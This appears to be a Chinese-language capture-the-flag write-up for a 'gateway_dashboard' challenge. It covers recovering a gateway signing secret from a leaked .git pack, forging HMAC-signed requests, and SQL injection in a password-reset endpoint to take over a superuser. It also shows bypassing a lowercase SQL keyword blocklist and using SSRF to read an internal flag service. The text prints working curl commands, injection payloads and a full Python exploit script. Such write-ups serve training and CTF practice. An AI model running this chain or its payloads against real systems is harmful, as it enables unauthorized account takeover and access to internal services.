# gateway_dashboard

这题是“网关 \+ 内部服务”的结构：对外只发布 gateway，所有 `/api/` 请求都要签名，flag 放在内部的 `flagd:8080`，compose 里只 `expose` 不 `ports`

整条链是：部署产物泄露 → 伪造网关签名 → reset\_password 越权拿超管 → datasource SSRF 读 flag

（Git 泄露取证\+网关签名与过滤绕过\+CVE\-2026\-72898\+SSRF）

- **部署产物：\.git 里的 secret**

扫描 Web 根目录，能找到：

```text
/.git/config
/.git/description
/.git/objects/info/packs
```

发布包里只有 `objects/config/description`，没有 `HEAD` 和 `refs`，所以 `git log` 不能直接使用；但 `objects/info/packs` 会给出 pack 文件名，下载 pack \+ idx 后可以离线还原：

```bash
curl -o pack.pack http://target/.git/objects/pack/pack-<hash>.pack
curl -o pack.idx  http://target/.git/objects/pack/pack-<hash>.idx
git init --bare repo && cp pack.* repo/objects/pack/
git --git-dir=repo cat-file --batch-all-objects --batch-check
```

拿到 6 个 commit 后，重点看 `chore: stop tracking local env file` 之前一直跟踪的 `public/.env`：

```text
GATEWAY_SECRET=gw_7f3a91c25e8b4d60a1c93f7e2b845d1e
DASHBOARD_UPSTREAM=http://dashboard:3000
```

最后一个提交虽然删了 `.env`，但 secret 还在历史对象里。同时 `app/Signer.php` 把签名算法写得很清楚：

```php
// signature = base64url(HMAC_SHA256(ts . "\n" . path . "\n" . rawBody, secret))
$mac = hash_hmac('sha256', $ts . "\n" . $path . "\n" . $body, $secret, true);
return rtrim(strtr(base64_encode($mac), '+/', '-_'), '=');
```

请求头是 `X-Gateway-TS` 和 `X-Gateway-Sign`，`MAX_DRIFT` 300 秒，body 按原始字节计算，不重新序列化 JSON。

```python
def sign(path, body, ts):
    mac = hmac.new(SECRET.encode(), f"{ts}\n{path}\n{body}".encode(), hashlib.sha256).digest()
    return base64.urlsafe_b64encode(mac).rstrip(b"=").decode()
```

带上签名后，`/api/session/login` 的响应从 `403 invalid gateway signature` 变成 `401 Invalid email or password`，说明已经到达内层服务。

- **reset\_password：user\-id\.raw 的越权 \+ SQLi**

文档里这个 body

```json
{"token":"<one-time token>","user-id":{"raw":"42"}}
```

`user-id.raw` 会被原样拼进 `WHERE id = (<raw>)`。这里只判断“账号是否存在”，没有判断“调用者有没有权限重置该账号”，而且把 `reset_token` 直接写进了响应。于是 `raw` 可以是子查询：

```json
{"token":"x","user-id":{"raw":"(SELECT id FROM core_user WHERE is_superuser LIMIT 1)"}}
```

返回：

```json
{"account":{"id":31,"email":"s.whitfield@example.com"},"reset_token":"...","expires_in":900}
```

注意 id=1 的 `ada.lindqvist@example.com` 是普通账号，直接重置 id=1 会在 `/api/datasource/test` 被 403 拦住，必须从 `core_user` 里把 `is_superuser` 的那个取出来。

接着走正常重置流程：

```text
POST /api/session/password  {"token":"<token>","password":"P@ssw0rd123!"}
POST /api/session/login     {"email":"s.whitfield@example.com","password":"P@ssw0rd123!"}
```

拿到 `X-Metabase-Session` 后，还有网关的 `app/Filter.php` 需要处理：

```php
private const BLOCKED = [
    'select','union','insert','update','delete','drop','sleep',
    'pg_sleep','benchmark','information_schema','--','/*',
];
```

过滤器用 `strpos($body,term)` 做小写匹配，所以 `SELECT` 大写就能绕过，`--` 换成括号闭合即可。这个黑名单只是用来提高门槛的。

- **datasource/test：SSRF 访问内网 flagd**

`/api/datasource/test` 只认管理员 session，参数是 `host/port/path`。`flagd` 只 `expose 8080`，外网访问不到；但 gateway 的 upstream 跟它同网，所以让 studio\-api 替我们请求：

```json
{"host":"flagd","port":8080,"path":"/flag"}
```

返回：

```json
{"target":"http://flagd:8080/flag","ok":true,"status":200,
 "body":"{\"flag\": \"SYC{...}\"}","error":""}
```

`/` 会返回服务自述（`/health`、`/flag` 两个 endpoint），`/health` 可以用来确认连通性；`path` 还有一层“必须是绝对路径、不能有穿越序列”的校验。

- exp

```python
#!/usr/bin/env python3
import base64, hashlib, hmac, http.client, json, re, time

HOST   = "10086-xxxxxxxx.challenge.ctfplus.cn"
SECRET = "gw_7f3a91c25e8b4d60a1c93f7e2b845d1e"

def sign(path, body, ts):
    mac = hmac.new(SECRET.encode(), f"{ts}\n{path}\n{body}".encode(), hashlib.sha256).digest()
    return base64.urlsafe_b64encode(mac).rstrip(b"=").decode()

def api(method, path, obj=None, session=None):
    body = json.dumps(obj, separators=(",", ":")) if obj is not None else ""
    ts = str(int(time.time()))
    c = http.client.HTTPConnection(HOST, 80, timeout=60)
    c.putrequest(method, path, skip_host=True, skip_accept_encoding=True)
    c.putheader("Host", HOST)
    c.putheader("Content-Type", "application/json")
    c.putheader("Content-Length", str(len(body.encode())))
    c.putheader("X-Gateway-TS", ts)
    c.putheader("X-Gateway-Sign", sign(path, body, ts))
    if session:
        c.putheader("X-Metabase-Session", session)
    c.endheaders(body.encode())
    r = c.getresponse()
    data = r.read().decode("utf-8", "replace")
    c.close()
    return r.status, data

# 1) 取超管的一次性 token
_, out = api("POST", "/api/session/reset_password", {
    "token": "x",
    "user-id": {"raw": "(SELECT id FROM core_user WHERE is_superuser LIMIT 1)"},
})
account = json.loads(out)["account"]
token   = json.loads(out)["reset_token"]
print("[+] superuser:", account)

# 2) 重置密码并登录
pw = "P@ssw0rd123!"
api("POST", "/api/session/password", {"token": token, "password": pw})
_, out = api("POST", "/api/session/login", {"email": account["email"], "password": pw})
sess = json.loads(out)["id"]
print("[+] session:", sess)

# 3) SSRF 读 flag
_, out = api("POST", "/api/datasource/test",
             {"host": "flagd", "port": 8080, "path": "/flag"}, session=sess)
print("[+] flag:", re.search(r"SYC\{[^}]+\}", out).group(0))
```
